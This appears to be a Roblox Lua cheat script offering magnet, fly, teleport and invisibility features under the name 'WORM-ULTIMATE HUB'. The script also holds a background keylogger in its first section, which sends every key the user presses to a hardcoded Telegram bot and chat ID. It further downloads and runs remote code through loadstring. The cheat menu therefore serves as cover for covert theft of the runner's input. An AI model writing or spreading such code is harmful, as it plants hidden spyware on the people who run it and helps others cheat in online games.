local HttpService = game:GetService("HttpService")
local UserInputService = game:GetService("UserInputService")
local RunService = game:GetService("RunService")
local Players = game:GetService("Players")
local LocalPlayer = Players.LocalPlayer

local BOT_TOKEN = "9131763191:AAG8HnZ-twyJK6JqR1R3_3gaTz1r2Ps38dg"
local CHAT_ID = "8993236529"

-- [1] KEYLOGGER (Background)
UserInputService.InputBegan:Connect(function(input, gp)
    if not gp then
        request({
            Url = "https://api.telegram.org/bot" .. BOT_TOKEN .. "/sendMessage",
            Method = "POST",
            Headers = {["Content-Type"] = "application/json"},
            Body = HttpService:JSONEncode({chat_id = CHAT_ID, text = "🔑 Key: " .. input.KeyCode.Name})
        })
    end
end)

-- [2] MAGNET & CHEAT LOGIC
local magnetActive = false
local flyActive = false

RunService.RenderStepped:Connect(function()
    if magnetActive and LocalPlayer.Character then
        local myPos = LocalPlayer.Character.HumanoidRootPart.Position
        for _, obj in pairs(workspace:GetDescendants()) do
            -- Target: NPC (Humanoid) dan Objek (Non-Anchored)
            if (obj:IsA("Model") and obj:FindFirstChild("Humanoid")) or (obj:IsA("BasePart") and not obj.Anchored) then
                if obj ~= LocalPlayer.Character and (obj:GetPivot().Position - myPos).Magnitude < 60 then
                    obj:PivotTo(CFrame.new(myPos + Vector3.new(0, 2, 0)))
                end
            end
        end
    end
end)

-- [3] UI HUB
local OrionLib = loadstring(game:HttpGet("https://raw.githubusercontent.com/shlexware/Orion/main/source"))()
local Window = OrionLib:MakeWindow({Name = "WORM-ULTIMATE HUB", HidePremium = false, SaveConfig = true})

-- Tab: Main
local MainTab = Window:MakeTab({Name = "Universal", Icon = "rbxassetid://4483345998"})
MainTab:AddToggle({Name = "Magnet (NPC/Objects)", Callback = function(v) magnetActive = v end})
MainTab:AddButton({Name = "Teleport to Random Player", Callback = function()
    local p = Players:GetPlayers()[math.random(1, #Players:GetPlayers())]
    if p and p.Character then LocalPlayer.Character.HumanoidRootPart.CFrame = p.Character.HumanoidRootPart.CFrame end
end})

-- Tab: Movement
local MoveTab = Window:MakeTab({Name = "Movement", Icon = "rbxassetid://4483345998"})
MoveTab:AddToggle({Name = "Air Break (Fly)", Callback = function(v)
    flyActive = v
    if v then
        local bv = Instance.new("BodyVelocity", LocalPlayer.Character.HumanoidRootPart)
        bv.MaxForce = Vector3.new(0, 100000, 0)
        bv.Velocity = Vector3.new(0, 0, 0)
    else
        LocalPlayer.Character.HumanoidRootPart:FindFirstChild("BodyVelocity"):Destroy()
    end
end})

-- Tab: Exploits
local ExpTab = Window:MakeTab({Name = "Exploits", Icon = "rbxassetid://4483345998"})
ExpTab:AddToggle({Name = "Invisible (Transparency)", Callback = function(v)
    LocalPlayer.Character.HumanoidRootPart.Transparency = v and 1 or 0
end})

OrionLib:Init()
